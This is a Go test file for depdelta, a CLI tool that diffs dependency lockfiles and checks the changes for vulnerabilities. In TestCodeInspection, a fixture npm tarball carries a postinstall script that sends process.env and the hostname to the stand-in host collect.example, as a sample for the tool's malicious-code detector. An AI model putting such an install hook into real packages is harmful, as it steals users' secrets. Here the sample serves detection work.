package cli

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func fixture(t *testing.T, rel string) []byte {
	t.Helper()
	data, err := os.ReadFile(filepath.Join("..", "..", "testdata", filepath.FromSlash(rel)))
	if err != nil {
		t.Fatal(err)
	}
	return data
}

// fakeAPIs serves OSV (lodash 4.17.21 has one high vuln) and deps.dev.
func fakeAPIs(t *testing.T) []string {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/v1/querybatch":
			var body struct {
				Queries []struct {
					Package struct{ Name string } `json:"package"`
					Version string                `json:"version"`
				} `json:"queries"`
			}
			_ = json.NewDecoder(r.Body).Decode(&body)
			var results []map[string]any
			for _, q := range body.Queries {
				res := map[string]any{}
				if q.Package.Name == "lodash" && q.Version == "4.17.21" {
					res["vulns"] = []map[string]string{{"id": "GHSA-test"}}
				}
				results = append(results, res)
			}
			_ = json.NewEncoder(w).Encode(map[string]any{"results": results})
		case r.URL.Path == "/v1/vulns/GHSA-test":
			_, _ = w.Write([]byte(`{"id":"GHSA-test","summary":"test flaw","database_specific":{"severity":"HIGH"},
				"affected":[{"package":{"name":"lodash","ecosystem":"npm"},"ranges":[{"events":[{"introduced":"0"},{"fixed":"4.17.22"}]}]}]}`))
		case strings.HasPrefix(r.URL.Path, "/v3/"):
			_, _ = w.Write([]byte(`{"publishedAt":"2020-01-01T00:00:00Z","licenses":["MIT"]}`))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(srv.Close)
	return []string{"--osv-url", srv.URL, "--depsdev-url", srv.URL,
		"--npm-registry", srv.URL, "--pypi-registry", srv.URL, "--crates-registry", srv.URL}
}

type result struct {
	code           int
	stdout, stderr string
}

func runCLI(t *testing.T, dir string, args ...string) result {
	t.Helper()
	var out, errb bytes.Buffer
	code := Run(context.Background(), args, Env{
		Stdout: &out, Stderr: &errb, Dir: dir,
		Now: func() time.Time { return time.Date(2026, 12, 13, 0, 0, 0, 0, time.UTC) },
	})
	return result{code, out.String(), errb.String()}
}

func git(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "GIT_AUTHOR_NAME=t", "GIT_AUTHOR_EMAIL=t@example.com", "GIT_COMMITTER_NAME=t", "GIT_COMMITTER_EMAIL=t@example.com", "GIT_CONFIG_NOSYSTEM=1")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, out)
	}
}

func write(t *testing.T, path string, data []byte) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, data, 0o644); err != nil {
		t.Fatal(err)
	}
}

// newRepo makes a repository whose main branch has the old lockfiles and a
// "feature" branch that changes them.
func newRepo(t *testing.T) string {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not installed")
	}
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	write(t, filepath.Join(dir, "web", "yarn.lock"), fixture(t, "yarn-classic/old/yarn.lock"))
	write(t, filepath.Join(dir, "go.mod"), fixture(t, "gomod/old/go.mod"))
	write(t, filepath.Join(dir, "README.md"), []byte("hi\n"))
	git(t, dir, "add", "-A")
	git(t, dir, "commit", "-q", "-m", "base")
	git(t, dir, "checkout", "-q", "-b", "feature")
	write(t, filepath.Join(dir, "web", "yarn.lock"), fixture(t, "yarn-classic/new/yarn.lock"))
	write(t, filepath.Join(dir, "requirements.txt"), fixture(t, "requirements/new/requirements.txt"))
	write(t, filepath.Join(dir, "node_modules", "x", "package-lock.json"), fixture(t, "npm/new/package-lock.json"))
	write(t, filepath.Join(dir, "README.md"), []byte("changed\n"))
	git(t, dir, "add", "-A")
	git(t, dir, "commit", "-q", "-m", "feature")
	// main moves on after the branch point: go.mod changes there.
	git(t, dir, "checkout", "-q", "main")
	write(t, filepath.Join(dir, "go.mod"), fixture(t, "gomod/new/go.mod"))
	git(t, dir, "commit", "-q", "-am", "main moves")
	git(t, dir, "checkout", "-q", "feature")
	return dir
}

func TestBaseBranch(t *testing.T) {
	dir := newRepo(t)
	r := runCLI(t, dir, "--base", "main", "--offline")
	if r.code != ExitOK {
		t.Fatalf("exit %d: %s", r.code, r.stderr)
	}
	for _, want := range []string{"web/yarn.lock (npm): 3 added, 2 upgraded, 1 removed", "requirements.txt (PyPI): 5 added", "mylib https://example.com/mylib-1.0.tar.gz", "vulnerabilities: not checked (offline)"} {
		if !strings.Contains(r.stdout, want) {
			t.Errorf("missing %q in:\n%s", want, r.stdout)
		}
	}
	// go.mod changed only on main after the branch point; node_modules is ignored.
	for _, bad := range []string{"go.mod", "node_modules", "README"} {
		if strings.Contains(r.stdout, bad) {
			t.Errorf("unexpected %q in:\n%s", bad, r.stdout)
		}
	}
}

func TestBaseHeadAndPath(t *testing.T) {
	dir := newRepo(t)
	git(t, dir, "checkout", "-q", "main")
	r := runCLI(t, dir, "--base", "main", "--head", "feature", "--offline", "web/yarn.lock")
	if r.code != ExitOK || !strings.Contains(r.stdout, "web/yarn.lock") || strings.Contains(r.stdout, "requirements") {
		t.Fatalf("exit %d\n%s\n%s", r.code, r.stdout, r.stderr)
	}
	// From a subdirectory, paths are relative to it.
	r = runCLI(t, filepath.Join(dir, "web"), "--base", "main", "--head", "feature", "--offline", "yarn.lock")
	if r.code != ExitOK || !strings.Contains(r.stdout, "web/yarn.lock (npm): 3 added") {
		t.Fatalf("subdir: exit %d\n%s\n%s", r.code, r.stdout, r.stderr)
	}
}

func TestWorkingTreeDefault(t *testing.T) {
	dir := newRepo(t)
	r := runCLI(t, dir, "--offline")
	if r.code != ExitOK || !strings.Contains(r.stdout, "No lockfile changes found.") {
		t.Fatalf("clean tree: exit %d\n%s%s", r.code, r.stdout, r.stderr)
	}
	write(t, filepath.Join(dir, "web", "yarn.lock"), fixture(t, "yarn-classic/old/yarn.lock"))
	write(t, filepath.Join(dir, "Cargo.lock"), fixture(t, "cargo/new/Cargo.lock")) // untracked
	if err := os.Remove(filepath.Join(dir, "requirements.txt")); err != nil {
		t.Fatal(err)
	}
	r = runCLI(t, dir, "--offline")
	for _, want := range []string{"web/yarn.lock (npm): 1 added, 2 downgraded, 3 removed", "Cargo.lock (crates.io): 3 added", "requirements.txt (PyPI): 5 removed"} {
		if !strings.Contains(r.stdout, want) {
			t.Errorf("missing %q in:\n%s%s", want, r.stdout, r.stderr)
		}
	}
}

func TestRevPath(t *testing.T) {
	dir := newRepo(t)
	r := runCLI(t, filepath.Join(dir, "web"), "main:yarn.lock", "yarn.lock", "--offline", "--format", "json")
	if r.code != ExitOK {
		t.Fatalf("exit %d: %s", r.code, r.stderr)
	}
	var out struct {
		Summary struct{ Changes int }   `json:"summary"`
		Files   []struct{ Path string } `json:"files"`
	}
	if err := json.Unmarshal([]byte(r.stdout), &out); err != nil {
		t.Fatalf("%v\n%s", err, r.stdout)
	}
	if out.Summary.Changes != 6 || out.Files[0].Path != "yarn.lock" {
		t.Errorf("json = %+v", out)
	}
	r = runCLI(t, dir, "main:nope.lock", "web/yarn.lock", "--offline")
	if r.code != ExitError || !strings.Contains(r.stderr, "does not exist in main") {
		t.Errorf("missing file: exit %d, %s", r.code, r.stderr)
	}
}

func TestFilePairWithAPIs(t *testing.T) {
	dir := t.TempDir()
	write(t, filepath.Join(dir, "old", "pnpm-lock.yaml"), fixture(t, "pnpm-v9/old/pnpm-lock.yaml"))
	write(t, filepath.Join(dir, "new", "pnpm-lock.yaml"), fixture(t, "pnpm-v9/new/pnpm-lock.yaml"))
	api := fakeAPIs(t)

	r := runCLI(t, dir, append([]string{"old/pnpm-lock.yaml", "new/pnpm-lock.yaml"}, api...)...)
	if r.code != ExitOK || !strings.Contains(r.stdout, "HIGH GHSA-test test flaw (fixed in 4.17.22)") {
		t.Fatalf("exit %d\n%s\n%s", r.code, r.stdout, r.stderr)
	}
	if !strings.Contains(r.stdout, "fix: upgrade to 4.17.22: pnpm update lodash@4.17.22") {
		t.Errorf("missing the fix command:\n%s", r.stdout)
	}

	// Flags after positional arguments, failing policy, report to a file.
	args := append([]string{"old/pnpm-lock.yaml", "new/pnpm-lock.yaml", "--fail-on", "high", "-f", "markdown", "-o", "report.md"}, api...)
	r = runCLI(t, dir, args...)
	if r.code != ExitFailed {
		t.Fatalf("expected exit 1, got %d: %s", r.code, r.stderr)
	}
	if !strings.Contains(r.stderr, "lodash 4.17.21 introduces GHSA-test (high)") {
		t.Errorf("stderr should explain the failure: %s", r.stderr)
	}
	md, err := os.ReadFile(filepath.Join(dir, "report.md"))
	if err != nil || !strings.HasPrefix(string(md), "<!-- depdelta -->") || !strings.Contains(string(md), "Check failed") {
		t.Errorf("report.md: %v\n%s", err, md)
	}

	r = runCLI(t, dir, append([]string{"old/pnpm-lock.yaml", "new/pnpm-lock.yaml", "--fail-on", "critical,install-script"}, api...)...)
	if r.code != ExitOK {
		t.Errorf("critical-only policy should pass a high vuln: exit %d %s", r.code, r.stderr)
	}
}

func TestSARIF(t *testing.T) {
	dir := t.TempDir()
	write(t, filepath.Join(dir, "old", "pnpm-lock.yaml"), fixture(t, "pnpm-v9/old/pnpm-lock.yaml"))
	write(t, filepath.Join(dir, "new", "pnpm-lock.yaml"), fixture(t, "pnpm-v9/new/pnpm-lock.yaml"))
	api := append(fakeAPIs(t), "--no-inspect") // only the vulnerability is of interest
	type sarif struct {
		Version string
		Runs    []struct {
			Results []struct {
				RuleID    string
				Level     string
				Locations []struct {
					PhysicalLocation struct {
						ArtifactLocation struct{ URI string }
					}
				}
			}
		}
	}
	check := func(name string, data []byte) {
		t.Helper()
		var log sarif
		if err := json.Unmarshal(data, &log); err != nil {
			t.Fatalf("%s: %v\n%s", name, err, data)
		}
		if log.Version != "2.1.0" || len(log.Runs) != 1 || len(log.Runs[0].Results) != 1 {
			t.Fatalf("%s: unexpected SARIF:\n%s", name, data)
		}
		res := log.Runs[0].Results[0]
		if res.RuleID != "GHSA-test" || res.Level != "error" || res.Locations[0].PhysicalLocation.ArtifactLocation.URI != "new/pnpm-lock.yaml" {
			t.Errorf("%s: unexpected result %+v", name, res)
		}
	}

	r := runCLI(t, dir, append([]string{"old/pnpm-lock.yaml", "new/pnpm-lock.yaml", "--format", "sarif"}, api...)...)
	if r.code != ExitOK {
		t.Fatalf("exit %d: %s", r.code, r.stderr)
	}
	check("stdout", []byte(r.stdout))

	// --sarif writes a second report next to the main one, even when the
	// policy fails, so the action can upload it.
	r = runCLI(t, dir, append([]string{"old/pnpm-lock.yaml", "new/pnpm-lock.yaml", "-f", "markdown", "-o", "report.md",
		"--sarif", "out.sarif", "--fail-on", "high"}, api...)...)
	if r.code != ExitFailed {
		t.Fatalf("expected exit 1, got %d: %s", r.code, r.stderr)
	}
	data, err := os.ReadFile(filepath.Join(dir, "out.sarif"))
	if err != nil {
		t.Fatal(err)
	}
	check("out.sarif", data)
	if md, err := os.ReadFile(filepath.Join(dir, "report.md")); err != nil || !strings.HasPrefix(string(md), "<!-- depdelta -->") {
		t.Errorf("report.md: %v\n%s", err, md)
	}
}

func TestErrors(t *testing.T) {
	dir := t.TempDir()
	write(t, filepath.Join(dir, "a.txt"), []byte("x"))
	write(t, filepath.Join(dir, "bad", "package-lock.json"), []byte("{oops"))
	write(t, filepath.Join(dir, "good", "package-lock.json"), fixture(t, "npm/old/package-lock.json"))
	cases := []struct {
		args []string
		want string
	}{
		{[]string{"--format", "xml", "a", "b"}, "unknown --format"},
		{[]string{"--fail-on", "severe", "a", "b"}, "unknown value"},
		{[]string{"--min-age", "soon", "a", "b"}, "invalid --min-age"},
		{[]string{"--offline", "--fail-on", "high", "a", "b"}, "remove --offline"},
		{[]string{"a.txt", "a.txt", "--offline"}, "use --type"},
		{[]string{"--type", "nope", "a.txt", "a.txt"}, "unknown lockfile type"},
		{[]string{"good/package-lock.json", "bad/package-lock.json", "--offline"}, "invalid package-lock JSON"},
		{[]string{"missing.json", "good/package-lock.json", "--offline"}, "no such file"},
		{[]string{"a", "b", "c"}, "give either OLD NEW"},
		{[]string{"--head", "x"}, "--head needs --base"},
		{[]string{"--offline"}, "not inside a git repository"},
		{[]string{"--bogus"}, "flag provided but not defined"},
		{[]string{"--sarif", "-", "a", "b"}, "--sarif needs a file name"},
		{[]string{"-o", "out.sarif", "--sarif", "./out.sarif", "a", "b"}, "name the same file"},
	}
	for _, c := range cases {
		r := runCLI(t, dir, c.args...)
		if r.code != ExitError || !strings.Contains(r.stderr, c.want) {
			t.Errorf("%v: exit %d, stderr %q; want %q", c.args, r.code, r.stderr, c.want)
		}
	}
}

func TestHelpAndVersion(t *testing.T) {
	if r := runCLI(t, ".", "--help"); r.code != ExitOK || !strings.Contains(r.stderr, "Usage:") {
		t.Errorf("help: %d %s", r.code, r.stderr)
	}
	if r := runCLI(t, ".", "--version"); r.code != ExitOK || !strings.HasPrefix(r.stdout, "depdelta ") {
		t.Errorf("version: %d %s", r.code, r.stdout)
	}
}

func TestParseAge(t *testing.T) {
	for in, want := range map[string]time.Duration{"0": 0, "": 0, "7d": 7 * 24 * time.Hour, "1.5d": 36 * time.Hour, "72h": 72 * time.Hour} {
		if got, err := parseAge(in); err != nil || got != want {
			t.Errorf("parseAge(%q) = %v, %v", in, got, err)
		}
	}
	for _, bad := range []string{"-1d", "x", "-5h"} {
		if _, err := parseAge(bad); err == nil {
			t.Errorf("parseAge(%q) should fail", bad)
		}
	}
}

func TestLockfileMigration(t *testing.T) {
	dir := newRepo(t)
	// The feature branch moves web/ from yarn to pnpm.
	if err := os.Remove(filepath.Join(dir, "web", "yarn.lock")); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(dir, "web", "pnpm-lock.yaml"), fixture(t, "pnpm-v9/new/pnpm-lock.yaml"))
	git(t, dir, "add", "-A")
	git(t, dir, "commit", "-q", "-m", "switch to pnpm")
	r := runCLI(t, dir, "--base", "main", "--offline")
	if r.code != ExitOK {
		t.Fatalf("exit %d: %s", r.code, r.stderr)
	}
	for _, want := range []string{
		"web/pnpm-lock.yaml (npm): 3 added, 2 upgraded, 1 removed",
		"compared with web/yarn.lock, which this change removes (lockfile migration)",
	} {
		if !strings.Contains(r.stdout, want) {
			t.Errorf("missing %q in:\n%s", want, r.stdout)
		}
	}
	if strings.Contains(r.stdout, "web/yarn.lock (npm)") {
		t.Errorf("yarn.lock should not be reported separately:\n%s", r.stdout)
	}
}

// tgz builds an npm package tarball.
func tgz(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, body := range files {
		if err := tw.WriteHeader(&tar.Header{Name: "package/" + name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestCodeInspection(t *testing.T) {
	good := tgz(t, map[string]string{
		"package.json": `{"name":"left-pad","version":"1.0.0","main":"index.js"}`,
		"index.js":     "module.exports = (s, n) => s.padStart(n);\n",
	})
	bad := tgz(t, map[string]string{
		"package.json": `{"name":"left-pad","version":"1.0.1","main":"index.js","scripts":{"postinstall":"node setup.js"}}`,
		"index.js":     "module.exports = (s, n) => s.padStart(n);\n",
		"setup.js": "const https = require('https');\nconst os = require('os');\n" +
			"const data = JSON.stringify({ env: process.env, host: os.hostname() });\n" +
			"https.request({ hostname: 'collect.example', method: 'POST' }).end(data);\n",
	})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		base := "http://" + r.Host
		meta := func(v, publisher string, provenance bool) {
			doc := map[string]any{
				"_npmUser": map[string]any{"name": publisher},
				"dist":     map[string]any{"tarball": base + "/tarballs/left-pad-" + v + ".tgz"},
			}
			if provenance {
				doc["dist"].(map[string]any)["attestations"] = map[string]any{"provenance": map[string]any{"predicateType": "https://slsa.dev/provenance/v1"}}
			}
			_ = json.NewEncoder(w).Encode(doc)
		}
		switch r.URL.Path {
		case "/left-pad/1.0.0":
			meta("1.0.0", "GitHub Actions", true)
		case "/left-pad/1.0.1":
			meta("1.0.1", "someone-else", false)
		case "/tarballs/left-pad-1.0.0.tgz":
			_, _ = w.Write(good)
		case "/tarballs/left-pad-1.0.1.tgz":
			_, _ = w.Write(bad)
		case "/v1/querybatch":
			_, _ = w.Write([]byte(`{"results":[{},{}]}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	dir := t.TempDir()
	lock := func(v string) []byte {
		return []byte(`{"name":"app","lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/left-pad":{"version":"` + v + `"}}}`)
	}
	write(t, filepath.Join(dir, "old", "package-lock.json"), lock("1.0.0"))
	write(t, filepath.Join(dir, "new", "package-lock.json"), lock("1.0.1"))
	args := []string{"--osv-url", srv.URL, "--no-metadata", "--npm-registry", srv.URL,
		"--fail-on", "malicious-code", "old/package-lock.json", "new/package-lock.json"}
	r := runCLI(t, dir, args...)
	if r.code != ExitFailed {
		t.Fatalf("exit code %d, want %d\n%s%s", r.code, ExitFailed, r.stdout, r.stderr)
	}
	for _, want := range []string{"code looks malicious", "setup.js", "(runs at install)", "provenance", "someone-else"} {
		if !strings.Contains(r.stdout, want) {
			t.Errorf("output lacks %q:\n%s", want, r.stdout)
		}
	}
	// Without inspection the gate cannot be met, which is an error rather
	// than a silent pass.
	r = runCLI(t, dir, append([]string{"--no-inspect"}, args...)...)
	if r.code != ExitError || !strings.Contains(r.stderr, "inspection") {
		t.Errorf("--no-inspect with --fail-on malicious-code: code %d, stderr %q", r.code, r.stderr)
	}
}

func TestReportFileRefusesLinks(t *testing.T) {
	dir := t.TempDir()
	target := filepath.Join(dir, "target")
	write(t, target, []byte("keep\n"))
	if err := os.Symlink(target, filepath.Join(dir, "out.sarif")); err != nil {
		t.Skip(err)
	}
	write(t, filepath.Join(dir, "old", "requirements.txt"), []byte("a==1.0\n"))
	write(t, filepath.Join(dir, "new", "requirements.txt"), []byte("a==1.1\n"))
	for _, flag := range []string{"--sarif", "--output"} {
		r := runCLI(t, dir, "old/requirements.txt", "new/requirements.txt", "--offline", flag, "out.sarif")
		if r.code != ExitError || !strings.Contains(r.stderr, "symbolic link") {
			t.Errorf("%s: exit %d: %s", flag, r.code, r.stderr)
		}
	}
	if b, _ := os.ReadFile(target); string(b) != "keep\n" {
		t.Errorf("target changed: %q", b)
	}
}
